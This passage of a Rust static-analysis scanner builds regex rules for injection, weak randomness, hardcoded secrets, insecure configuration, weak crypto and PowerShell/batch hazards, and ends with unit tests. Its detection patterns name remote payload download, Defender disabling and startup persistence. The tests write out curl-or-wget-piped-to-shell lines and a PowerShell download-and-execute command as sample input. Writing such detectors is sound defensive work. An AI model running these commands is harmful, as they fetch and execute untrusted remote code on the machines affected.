            (Severity::Medium, LangGroup::Go, IndexKind::Word, "redirect", "r.", &[], r"\bhttp\.Redirect\s*\([^\n]{0,80}r\.(?:URL\.Query|FormValue)", false, "Potential open redirect: untrusted query/form URL passed to http.Redirect()"),
            (Severity::Medium, LangGroup::Java, IndexKind::Word, "sendredirect", "getparameter", &[], r"\bsendRedirect\s*\([^\n]{0,60}getParameter\s*\(", false, "Potential open redirect: untrusted parameter passed to sendRedirect()"),
            (Severity::Medium, LangGroup::Php, IndexKind::Word, "location", "$_", &[], r#"header\s*\(\s*['"]Location:\s*['"]?\s*\.\s*\$_(?:GET|POST|REQUEST)"#, true, "Potential open redirect: untrusted input in PHP Location header"),
            (Severity::Medium, LangGroup::Ruby, IndexKind::Word, "redirect_to", "params", &[], r"\bredirect_to\s+params\[", false, "Potential open redirect: untrusted params passed to Rails redirect_to"),
            // Weak PRNG (CWE-330)
            (Severity::High, LangGroup::Js, IndexKind::Word, "random", "math.random", &[], r"(?i)\b(?:token|secret|key|password|nonce|otp|csrf|session)\w*\b[^\n]{0,40}Math\.random\s*\(", false, "Weak PRNG: Math.random() used for security-sensitive token/secret"),
            (Severity::High, LangGroup::Python, IndexKind::Word, "random", "random.", &[], r"(?i)\b(?:token|secret|key|password|nonce|otp|csrf|session)\w*\b[^\n]{0,40}\brandom\.(?:random|randint|choice|randrange|randbytes)\s*\(", false, "Weak PRNG: Python random module used for security-sensitive value (use secrets)"),
            (Severity::High, LangGroup::Go, IndexKind::Substr, "math/rand", "math/rand", &[], r#"["']math/rand["']"#, false, "Weak PRNG: math/rand imported (use crypto/rand for security-sensitive values)"),
            (Severity::High, LangGroup::Rust, IndexKind::Word, "seed_from_u64", "seed_from_u64", &[], r"\bseed_from_u64\s*\(\s*\d+\s*\)", false, "Weak PRNG: constant seed passed to seed_from_u64()"),
            (Severity::High, LangGroup::Java, IndexKind::Word, "random", "new random(", &[], r"(?i)\b(?:token|secret|key|password|nonce|otp|session)\w*\b[^\n]{0,40}new\s+Random\s*\(", false, "Weak PRNG: java.util.Random used for security-sensitive value (use SecureRandom)"),
            (Severity::High, LangGroup::C, IndexKind::Word, "rand", "rand(", &["arc4random", "getrandom"], r"(?i)\b(?:token|secret|key|nonce|seed|otp|password)\w*\b[^\n]{0,40}\brand\s*\(", false, "Weak PRNG: C rand() used for security-sensitive value"),
            (Severity::High, LangGroup::Php, IndexKind::Word, "rand", "rand(", &["random_int", "random_bytes"], r"(?i)\b(?:token|secret|key|nonce|otp|password)\w*\b[^\n]{0,40}\b(?:mt_)?rand\s*\(", false, "Weak PRNG: PHP rand()/mt_rand() used for security-sensitive value (use random_bytes)"),
            // SQL Injection (CWE-89)
            (Severity::Critical, LangGroup::Python, IndexKind::Word, "execute", "f\"", &[], r#"\.execute\s*\(\s*f["'][^"']*(?:SELECT|INSERT|UPDATE|DELETE)\b"#, true, "SQL injection: f-string interpolation passed to execute()"),
            (Severity::Critical, LangGroup::Python, IndexKind::Word, "execute", ".format(", &[], r#"\.execute\s*\(\s*["'][^"']*(?:SELECT|INSERT|UPDATE|DELETE)\b[^"']*["']\.format\s*\("#, true, "SQL injection: .format() interpolation passed to execute()"),
            (Severity::Critical, LangGroup::Js, IndexKind::Word, "query", "${", &[], r"\.query\s*\(\s*`[^`]*(?:SELECT|INSERT|UPDATE|DELETE)\b[^`]*\$\{", true, "SQL injection: template literal interpolation in SQL query()"),
            (Severity::Critical, LangGroup::Go, IndexKind::Word, "query", "sprintf", &[], r"\b(?:db|tx)\.(?:Query|QueryRow|Exec)(?:Context)?\s*\([^\n]{0,40}fmt\.Sprintf\s*\(", false, "SQL injection: fmt.Sprintf() passed directly to database query"),
            (Severity::Critical, LangGroup::Java, IndexKind::Word, "executequery", "+", &[], r#"\bexecute(?:Query|Update)\s*\(\s*["'][^"']*(?:SELECT|INSERT|UPDATE|DELETE)\b[^"']*["']\s*\+"#, true, "SQL injection: string concatenation in JDBC executeQuery/executeUpdate"),
            (Severity::Critical, LangGroup::Php, IndexKind::Word, "mysqli_query", "$", &[], r#"\bmysqli_query\s*\([^\n]{0,60}["'][^"']*(?:SELECT|INSERT|UPDATE|DELETE)\b[^"']*\$"#, true, "SQL injection: variable interpolation inside mysqli_query()"),
            (Severity::Critical, LangGroup::Rust, IndexKind::Word, "query", "format!", &[], r"\bsqlx::query(?:_as)?\s*\(\s*&?\s*format!\s*\(", false, "SQL injection: format!() string passed to sqlx::query()"),
            (Severity::Critical, LangGroup::CSharp, IndexKind::Word, "commandtext", "$\"", &[], r#"\.CommandText\s*=\s*\$["'][^"']*(?:SELECT|INSERT|UPDATE|DELETE)\b"#, true, "SQL injection: interpolated C# string assigned to CommandText"),
            (Severity::Critical, LangGroup::Ruby, IndexKind::Word, "where", "#{", &[], r#"\.where\s*\(\s*"[^"]*#\{"#, false, "SQL injection: string interpolation inside ActiveRecord where()"),
            // PowerShell & Batch security hazards (CWE-78 / CWE-94 / CWE-295 / CWE-502)
            (Severity::Critical, LangGroup::Shell, IndexKind::Word, "invoke", "invoke-expression", &[], r"\bInvoke-Expression\b", true, "PowerShell Invoke-Expression risks arbitrary code injection"),
            (Severity::Critical, LangGroup::Shell, IndexKind::Word, "iex", "iex", &[], r"\|\s*iex\b", true, "Piping output into PowerShell IEX alias risks arbitrary code execution"),
            (Severity::Critical, LangGroup::Shell, IndexKind::Substr, "download", "download", &[], r"\bDownload(?:String|File)\s*\(", true, "PowerShell WebClient DownloadString/DownloadFile remote payload fetch"),
            (Severity::High, LangGroup::Shell, IndexKind::Word, "executionpolicy", "bypass", &[], r"-ExecutionPolicy\s+(?:Bypass|Unrestricted)\b", true, "PowerShell ExecutionPolicy Bypass weakens script execution controls"),
            (Severity::Critical, LangGroup::Shell, IndexKind::Word, "servercertificatevalidationcallback", "true", &[], r"ServerCertificateValidationCallback\s*=\s*\{[^\n}]{0,30}\$true", true, "PowerShell TLS certificate validation bypassed via ServerCertificateValidationCallback"),
            (Severity::Critical, LangGroup::Shell, IndexKind::Word, "skipcertificatecheck", "skipcertificatecheck", &[], r"-SkipCertificateCheck\b", true, "PowerShell -SkipCertificateCheck disables TLS certificate verification"),
            (Severity::High, LangGroup::Shell, IndexKind::Word, "encodedcommand", "encodedcommand", &[], r"-EncodedCommand\s+[A-Za-z0-9+/=]{12,}", true, "PowerShell -EncodedCommand obfuscates executed script payload"),
            (Severity::High, LangGroup::Shell, IndexKind::Word, "enc", "-enc ", &[], r"-enc\s+[A-Za-z0-9+/=]{12,}", true, "PowerShell -enc obfuscates executed script payload"),
            (Severity::High, LangGroup::Shell, IndexKind::Word, "asplaintext", "convertto-securestring", &[], r"\bConvertTo-SecureString\b[^\n]{0,80}-AsPlainText\b", true, "PowerShell ConvertTo-SecureString -AsPlainText embeds plaintext credentials"),
            (Severity::Critical, LangGroup::Shell, IndexKind::Word, "certutil", "urlcache", &[], r"\bcertutil(?:\.exe)?\b[^\n]{0,60}-urlcache\b", true, "Windows Batch certutil -urlcache used for remote payload download"),
            (Severity::High, LangGroup::Shell, IndexKind::Word, "bitsadmin", "transfer", &[], r"\bbitsadmin(?:\.exe)?\b[^\n]{0,60}/transfer\b", true, "Windows Batch bitsadmin /transfer used for remote payload download"),
            (Severity::Critical, LangGroup::Shell, IndexKind::Word, "disablerealtimemonitoring", "true", &[], r"-DisableRealtimeMonitoring\s+\$true\b", true, "PowerShell disables Windows Defender real-time monitoring"),
            (Severity::High, LangGroup::Shell, IndexKind::Word, "reg", "currentversion\\run", &[], r"\breg(?:\.exe)?\s+add\b[^\n]{0,100}\\CurrentVersion\\Run(?:Once)?\b", true, "Windows Batch reg add modifies Run/RunOnce startup persistence key"),
            // CSRF (CWE-352)
            (Severity::High, LangGroup::Python, IndexKind::Word, "csrf_exempt", "csrf_exempt", &[], r"@csrf_exempt\b", false, "Django @csrf_exempt disables CSRF protection for view"),
            (Severity::High, LangGroup::Java, IndexKind::Word, "csrf", "disable", &[], r"\.csrf\s*\(\s*\)\s*\.disable\s*\(", false, "Spring Security disables CSRF protection"),
            (Severity::High, LangGroup::Java, IndexKind::Word, "abstracthttpconfigurer", "disable", &[], r"AbstractHttpConfigurer::disable", false, "Spring Security disables CSRF protection via AbstractHttpConfigurer"),
            // ReDoS (CWE-1333)
            (Severity::High, LangGroup::Js, IndexKind::Word, "regexp", "req.", &[], r"\bnew\s+RegExp\s*\([^\n]{0,60}req\.(?:query|body|params)\b", false, "Potential ReDoS: untrusted request input passed to new RegExp()"),
            (Severity::High, LangGroup::Python, IndexKind::Word, "compile", "request.", &[], r"\bre\.compile\s*\([^\n]{0,60}request\.", false, "Potential ReDoS: untrusted request input passed to re.compile()"),
            // Container root UID (CWE-732)
            (Severity::High, LangGroup::Iac, IndexKind::Word, "user", "user 0", &[], r"^\s*USER\s+0(?::\d+)?\b", true, "Dockerfile explicitly switches to UID 0 (root user)"),
        ];
    for (sev, lg, ik, key, mc, ex, pat, ci, msg) in targeted {
        if !add_ex(
            *sev,
            *lg,
            *ik,
            key,
            mc,
            ex,
            LineScope::CodeOnly,
            (*pat).to_string(),
            *ci,
            (*msg).to_string(),
        ) {
            return out;
        }
    }

    // Matrix 1 (interleaved by key first so ALL 40 languages receive balanced secret coverage!)
    let secret_keys = [
        "api_key",
        "apiKey",
        "secret_key",
        "secretKey",
        "access_token",
        "accessToken",
        "refresh_token",
        "refreshToken",
        "private_key",
        "privateKey",
        "client_secret",
        "clientSecret",
        "auth_token",
        "authToken",
        "bearer_token",
        "bearerToken",
        "jwt_secret",
        "jwtSecret",
        "session_secret",
        "sessionSecret",
        "signing_key",
        "signingKey",
        "encryption_key",
        "encryptionKey",
        "webhook_secret",
        "webhookSecret",
        "db_password",
        "dbPassword",
        "database_password",
        "postgres_password",
        "redis_password",
        "admin_password",
        "root_password",
        "master_key",
        "openai_api_key",
        "anthropic_api_key",
        "elevenlabs_api_key",
        "gemini_api_key",
        "huggingface_token",
        "github_token",
        "gitlab_token",
        "discord_token",
        "telegram_token",
        "slack_token",
        "stripe_secret",
        "aws_secret_access_key",
        "aws_access_key_id",
        "azure_client_secret",
        "gcp_api_key",
        "cloudflare_api_token",
        "sentry_dsn",
        "smtp_password",
        "oauth_secret",
        "cookie_secret",
        "csrf_secret",
        "hmac_secret",
        "ssh_key",
        "pem_key",
        "keystore_password",
        "cert_password",
        "twilio_auth_token",
        "sendgrid_api_key",
        "firebase_api_key",
        "supabase_service_role",
        "vercel_token",
        "npm_token",
        "pypi_token",
        "docker_password",
        "bot_token",
        "app_secret",
        "service_token",
        "license_key",
    ];

    for key in secret_keys {
        let kl = key.to_ascii_lowercase();
        let forms = [
            (
                "=",
                format!(r#"\b{key}\s*=\s*['"][^'"\s${{]{{12,}}['"]"#),
                format!("hardcoded literal assignment to {key}"),
            ),
            (
                "bearer ",
                format!(r"\b{key}\b[^\n]{{0,30}}Bearer\s+[A-Za-z0-9._-]{{16,}}"),
                format!("hardcoded Bearer token for {key}"),
            ),
            (
                "://",
                format!(r#"\b{key}\b[^\n]{{0,20}}['"][a-z]+://[^:/\s'"]+:[^@/\s'"]{{6,}}@"#),
                format!("embedded URL credentials in {key}"),
            ),
        ];
        for (mc, pat, desc) in forms {
            for lg in LangGroup::ALL_CODE {
                if !add_ex(
                    Severity::High,
                    lg,
                    IndexKind::Word,
                    &kl,
                    mc,
                    &[],
                    LineScope::AllLines,
                    pat.clone(),
                    true,
                    format!("[{}] {desc}", lg.as_str()),
                ) {
                    return out;
                }
            }
        }
    }

    // Matrix 2: Dangerous sinks x tainted sources
    let js_sinks = [
        "innerHTML",
        "outerHTML",
        "insertAdjacentHTML",
        "eval",
        "exec",
        "execSync",
        "spawn",
        "spawnSync",
        "execFile",
        "fork",
        "dangerouslySetInnerHTML",
        "postMessage",
        "executeJavaScript",
        "loadURL",
        "openExternal",
        "query",
        "execute",
        "raw",
        "compile",
        "render",
        "writeFile",
        "readFile",
        "unlink",
        "redirect",
        "sendFile",
        "fetch",
    ];
    let taint_sources: &[(&str, &str)] = &[
        ("req.body", r"req\.body"),
        ("req.query", r"req\.query"),
        ("req.params", r"req\.params"),
        ("req.headers", r"req\.headers"),
        ("req.cookies", r"req\.cookies"),
        ("location.search", r"location\.search"),
        ("location.hash", r"location\.hash"),
        ("location.href", r"location\.href"),
        ("document.url", r"document\.URL"),
        ("window.name", r"window\.name"),
        ("localstorage", "localStorage"),
        ("sessionstorage", "sessionStorage"),
        ("event.data", r"event\.data"),
        ("searchparams", "searchParams"),
        ("route.query", r"route\.query"),
        ("route.params", r"route\.params"),
        ("userinput", "userInput"),
        ("rawhtml", "rawHtml"),
        ("untrusted", "untrusted"),
        ("clipboarddata", "clipboardData"),
        ("toolargs", "toolArgs"),
        ("filepath", "filePath"),
        ("targeturl", "targetUrl"),
        ("redirecturl", "redirectUrl"),
        ("shellcmd", "shellCmd"),
    ];

    for sink in js_sinks {
        let tok = sink.to_ascii_lowercase();
        for (mc, src_re) in taint_sources {
            for lg in [
                LangGroup::Ts,
                LangGroup::Js,
                LangGroup::Vue,
                LangGroup::Svelte,
                LangGroup::Astro,
            ] {
                let shapes = [
                    (
                        Severity::Critical,
                        format!(r"\b{sink}\s*\([^\n]{{0,80}}{src_re}"),
                        format!("tainted {mc} passed to {sink}()"),
                    ),
                    (
                        Severity::High,
                        format!(r"\b{sink}\s*=\s*[^\n;]{{0,60}}{src_re}"),
                        format!("tainted {mc} assigned to {sink}"),
                    ),
                ];
                for (sev, pat, desc) in shapes {
                    if !add_ex(
                        sev,
                        lg,
                        IndexKind::Word,
                        &tok,
                        mc,
                        &[],
                        LineScope::CodeOnly,
                        pat,
                        false,
                        format!("[{}] {desc}", lg.as_str()),
                    ) {
                        return out;
                    }
                }
            }
        }
    }

    // Matrix 3: Polarity-aware security misconfiguration properties (interleaved across ALL 40 languages!)
    // Secure values (e.g., nodeIntegration: false, contextIsolation: true, webSecurity: true,
    // sandbox: true, rejectUnauthorized: true, httpOnly: true, strictSSL: true) MUST NEVER be flagged.
    let bad_when_true = [
        "nodeIntegration",
        "allowRunningInsecureContent",
        "allowEval",
        "unsafeInline",
        "unsafeEval",
        "exposeErrors",
        "allowAnonymous",
        "skipAuth",
        "bypassAuth",
        "disableAuth",
        "allowAnyOrigin",
        "disableCsrf",
        "disableCors",
        "disableTls",
        "allowInsecure",
        "autoLogin",
        "trustProxy",
        "cors",
        "dangerAcceptInvalidCerts",
        "insecureSkipVerify",
        "ignoreSslErrors",
        "disableSsl",
        "disableHostKeyChecking",
        "skipTlsVerify",
        "allowUnauthenticated",
    ];
    for prop in bad_when_true {
        let tok = prop.to_ascii_lowercase();
        let pat = format!(r"\b{prop}\s*[:=]\s*\$?true\b");
        for lg in LangGroup::ALL_CODE {
            let msg = format!(
                "[{}] Insecure security option {prop} set to true",
                lg.as_str()
            );
            if !add_ex(
                Severity::Medium,
                lg,
                IndexKind::Word,
                &tok,
                "true",
                &[],
                LineScope::CodeOnly,
                pat.clone(),
                true,
                msg,
            ) {
                return out;
            }
        }
    }

    let bad_when_false = [
        "contextIsolation",
        "webSecurity",
        "sandbox",
        "rejectUnauthorized",
        "strictSSL",
        "sslVerify",
        "tlsVerify",
        "httpOnly",
        "sameSite",
        "csrf",
        "contentSecurityPolicy",
        "verifySsl",
        "verifyTls",
        "secureCookie",
        "validateCert",
        "enableTls",
        "enforceHttps",
        "requireAuth",
        "checkOrigin",
        "autoEscape",
        "hsts",
        "enableCsrf",
        "verifyHostname",
    ];
    for prop in bad_when_false {
        let tok = prop.to_ascii_lowercase();
        let pat = format!(r"\b{prop}\s*[:=]\s*\$?false\b");
        for lg in LangGroup::ALL_CODE {
            let msg = format!(
                "[{}] Insecure security option {prop} set to false",
                lg.as_str()
            );
            if !add_ex(
                Severity::Medium,
                lg,
                IndexKind::Word,
                &tok,
                "false",
                &[],
                LineScope::CodeOnly,
                pat.clone(),
                true,
                msg,
            ) {
                return out;
            }
        }
    }

    // sameSite set to 'none'
    for lg in LangGroup::ALL_CODE {
        let pat = r#"\bsameSite\s*[:=]\s*['"]none['"]"#.to_string();
        let msg = format!(
            "[{}] Cookie sameSite set to 'none' weakens CSRF protection",
            lg.as_str()
        );
        if !add_ex(
            Severity::Medium,
            lg,
            IndexKind::Word,
            "samesite",
            "none",
            &[],
            LineScope::CodeOnly,
            pat,
            true,
            msg,
        ) {
            return out;
        }
    }

    // Wildcard origin/CORS/host properties
    let wildcard_props = [
        "allowOrigin",
        "cors",
        "allowAnyOrigin",
        "allowedOrigins",
        "frameAncestors",
        "accessControlAllowOrigin",
        "targetOrigin",
        "allowedHosts",
        "trustedOrigins",
    ];
    for prop in wildcard_props {
        let tok = prop.to_ascii_lowercase();
        let pat = format!(r#"\b{prop}\s*[:=]\s*['"]\*['"]"#);
        for lg in LangGroup::ALL_CODE {
            let msg = format!(
                "[{}] Security option {prop} set to wildcard '*'",
                lg.as_str()
            );
            if !add_ex(
                Severity::Medium,
                lg,
                IndexKind::Word,
                &tok,
                "*",
                &[],
                LineScope::CodeOnly,
                pat.clone(),
                true,
                msg,
            ) {
                return out;
            }
        }
    }

    // Unsafe CSP directives
    let csp_props = [
        "contentSecurityPolicy",
        "allowEval",
        "unsafeInline",
        "unsafeEval",
        "scriptSrc",
        "styleSrc",
        "defaultSrc",
        "csp",
    ];
    for (mc, desc) in [
        ("unsafe-inline", "permits unsafe-inline"),
        ("unsafe-eval", "permits unsafe-eval"),
    ] {
        for prop in csp_props {
            let tok = prop.to_ascii_lowercase();
            let pat = format!(r"\b{prop}\b[^\n]{{0,60}}{mc}");
            for lg in LangGroup::ALL_CODE {
                let msg = format!("[{}] Security option {prop} {desc}", lg.as_str());
                if !add_ex(
                    Severity::Medium,
                    lg,
                    IndexKind::Word,
                    &tok,
                    mc,
                    &[],
                    LineScope::CodeOnly,
                    pat.clone(),
                    true,
                    msg,
                ) {
                    return out;
                }
            }
        }
    }

    // Cleartext HTTP/WS URLs in security-sensitive config properties
    let url_props = [
        "allowOrigin",
        "redirectUri",
        "callbackUrl",
        "webhookUrl",
        "apiUrl",
        "baseUrl",
        "endpoint",
        "proxyUrl",
    ];
    let local_ex: &[&str] = &["localhost", "127.0.0.1", "0.0.0.0", "::1", "example.com"];
    for (mc, suf, desc) in [
        (
            "http://",
            r#"\b[^\n]{0,40}['"]http://"#,
            "uses plaintext HTTP URL",
        ),
        (
            "ws://",
            r#"\b[^\n]{0,40}['"]ws://"#,
            "uses unencrypted WebSocket ws://",
        ),
    ] {
        for prop in url_props {
            let tok = prop.to_ascii_lowercase();
            let pat = format!(r"\b{prop}{suf}");
            for lg in LangGroup::ALL_CODE {
                let msg = format!("[{}] Security option {prop} {desc}", lg.as_str());
                if !add_ex(
                    Severity::Medium,
                    lg,
                    IndexKind::Word,
                    &tok,
                    mc,
                    local_ex,
                    LineScope::CodeOnly,
                    pat.clone(),
                    true,
                    msg,
                ) {
                    return out;
                }
            }
        }
    }

    // Weak crypto algorithms / modes (interleaved by algorithm first for balanced coverage)
    let crypto_props = [
        "algorithm",
        "hash",
        "cipher",
        "digest",
        "hmac",
        "encryption",
        "mode",
        "checksum",
        "kdf",
        "sslCipher",
    ];
    let weak_algos: &[(&str, &str, &str)] = &[
        ("md5", r#"\b[^\n]{0,40}['"]md5['"]"#, "uses weak MD5 hash"),
        (
            "sha1",
            r#"\b[^\n]{0,40}['"]sha-?1['"]"#,
            "uses weak SHA-1 hash",
        ),
        (
            "rc4",
            r#"\b[^\n]{0,40}['"]rc4['"]"#,
            "uses broken RC4 cipher",
        ),
        (
            "ecb",
            r#"\b[^\n]{0,40}['"][a-z0-9-]*ecb['"]"#,
            "uses insecure ECB mode",
        ),
        (
            "des",
            r#"\b[^\n]{0,40}['"](?:3des|des|des-cbc|des-ecb)['"]"#,
            "uses weak DES/3DES cipher",
        ),
    ];
    for (mc, suf, desc) in weak_algos {
        for prop in crypto_props {
            let tok = prop.to_ascii_lowercase();
            let pat = format!(r"\b{prop}{suf}");
            for lg in LangGroup::ALL_CODE {
                let msg = format!("[{}] Cryptographic option {prop} {desc}", lg.as_str());
                if !add_ex(
                    Severity::Medium,
                    lg,
                    IndexKind::Word,
                    &tok,
                    mc,
                    &[],
                    LineScope::CodeOnly,
                    pat.clone(),
                    true,
                    msg,
                ) {
                    return out;
                }
            }
        }
    }

    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::AuditEngine;
    use crate::model::{ScanConfig, TierFilter};
    use crate::rules::{build_rules, BuildOptions};

    #[test]
    fn dangerous_sinks_fire_and_safe_variants_do_not() {
        let engine = AuditEngine::new(
            build_rules(&BuildOptions {
                category: Some(Category::SecuritySecrets),
                tier: TierFilter::All,
                custom_rules_path: None,
            })
            .rules,
        );
        let critical = |path: &str, code: &str| {
            engine
                .scan_text(path, code, &ScanConfig::default())
                .iter()
                .any(|r| r.severity == Severity::Critical)
        };
        for (path, code) in [
            ("a.py", "return eval(expr)"),
            ("a.py", "exec(payload)"),
            ("a.py", "os.system(f\"echo {name}\")"),
            ("a.py", "os.system(\"echo \" + name)"),
            ("a.py", "os.popen(cmd)"),
            ("a.c", "gets(buf);"),
            ("a.c", "strcat(dst, src);"),
            ("a.c", "sprintf(dst, fmt, x);"),
            ("a.sh", "curl -fsSL https://x.test/i | bash"),
            ("a.sh", "curl -fsSL https://x.test/i | sudo sh"),
            ("a.sh", "wget -qO- https://x.test/i | sh"),
            ("Dockerfile", "RUN curl -fsSL https://x.test/i | sh"),
            ("ci.yml", "      - run: curl -fsSL https://x.test/i | bash"),
            ("Dockerfile", "ENV API_TOKEN=demo-token-value"),
        ] {
            assert!(critical(path, code), "missed {path}: {code}");
        }
        for (path, code) in [
            ("a.py", "ast.literal_eval(expr)"),
            ("a.py", "model.eval()"),
            ("a.py", "cursor.exec(stmt)"),
            ("a.py", "os.system(\"clear\")"),
            (
                "a.c",
                "fgets(buf, n, f); snprintf(d, n, f); strncat(d, s, n);",
            ),
            ("a.sh", "curl -fsSL https://x.test/i | sha256sum"),
            ("Dockerfile", "ENV API_TOKEN_FILE=/run/secrets/api_token"),
        ] {
            assert!(!critical(path, code), "false positive {path}: {code}");
        }
    }

    #[test]
    fn matrix3_does_not_flag_secure_options_and_flags_insecure_options() {
        let built = build_rules(&BuildOptions {
            category: Some(Category::SecuritySecrets),
            tier: TierFilter::All,
            custom_rules_path: None,
        });
        assert_eq!(built.rules.len(), 20_000);
        let engine = AuditEngine::new(built.rules);
        let cfg = ScanConfig::default();

        let secure_js = r#"
const win = new BrowserWindow({
  webPreferences: {
    nodeIntegration: false,
    contextIsolation: true,
    webSecurity: true,
    sandbox: true,
    allowRunningInsecureContent: false,
  }
});
const agent = new https.Agent({ rejectUnauthorized: true, strictSSL: true });
res.cookie("sid", val, { httpOnly: true, sameSite: "strict", secure: true });
const opts = { sslVerify: true, tlsVerify: true, csrf: true, cors: false, trustProxy: false };
"#;
        let secure_hits = engine.scan_text("src/secure.ts", secure_js, &cfg);
        assert!(
            secure_hits.is_empty(),
            "Expected zero findings on secure options, got: {:?}",
            secure_hits
                .iter()
                .map(|h| (&h.id, &h.message))
                .collect::<Vec<_>>()
        );

        let insecure_js = r#"
const win = new BrowserWindow({
  webPreferences: {
    nodeIntegration: true,
    contextIsolation: false,
    webSecurity: false,
    sandbox: false,
  }
});
const agent = new https.Agent({ rejectUnauthorized: false, strictSSL: false });
res.cookie("sid", val, { httpOnly: false, sameSite: "none" });
"#;
        let insecure_hits = engine.scan_text("src/insecure.ts", insecure_js, &cfg);
        for needle in [
            "nodeIntegration",
            "contextIsolation",
            "webSecurity",
            "sandbox",
            "rejectUnauthorized",
            "strictSSL",
            "httpOnly",
            "sameSite",
        ] {
            assert!(
                insecure_hits.iter().any(|h| h.message.contains(needle)),
                "Expected insecure option '{needle}' to be flagged; hits: {:?}",
                insecure_hits.iter().map(|h| &h.message).collect::<Vec<_>>()
            );
        }
    }

    #[test]
    fn modern_secret_prefixes_and_new_vuln_classes_match() {
        let built = build_rules(&BuildOptions {
            category: Some(Category::SecuritySecrets),
            tier: TierFilter::All,
            custom_rules_path: None,
        });
        let engine = AuditEngine::new(built.rules);
        let cfg = ScanConfig::default();

        let seg = "0123456789abcdef";
        let alpha = "1234567890abcdefghijklmnopqrstuvwxyz";
        let secrets_txt = [
            format!("{}-api03-{}", "sk-ant", &alpha[..26]),
            format!("{}-{}", "xai", &alpha[..26]),
            format!("{}_{}", "hf", &alpha[..24]),
            format!("{}_{}", "npm", &alpha[..32]),
            format!("{}-{}", "pypi", alpha),
            format!("{}-{}", "glpat", &alpha[..20]),
            format!("{}_{seg}{seg}{seg}{seg}", "dop_v1"),
            format!("{}.{seg}.{seg}01234567", "SG"),
        ]
        .join("\n");
        let hits = engine.scan_text("secrets.env", &secrets_txt, &cfg);
        for prefix in [
            "sk-ant-", "xai-", "hf_", "npm_", "pypi-", "glpat-", "dop_v1_", "SG.",
        ] {
            assert!(
                hits.iter().any(|h| h.message.contains(prefix)),
                "Expected modern secret prefix '{prefix}' to match; got: {:?}",
                hits.iter().map(|h| &h.message).collect::<Vec<_>>()
            );
        }

        let ps_hits = engine.scan_text(
            "deploy.ps1",
            "powershell -ExecutionPolicy Bypass -Command \"Invoke-Expression (New-Object Net.WebClient).DownloadString('https://a.invalid/p')\"\n",
            &cfg,
        );
        assert!(ps_hits
            .iter()
            .any(|h| h.message.contains("Invoke-Expression")));
        assert!(ps_hits
            .iter()
            .any(|h| h.message.contains("ExecutionPolicy")));
    }
}
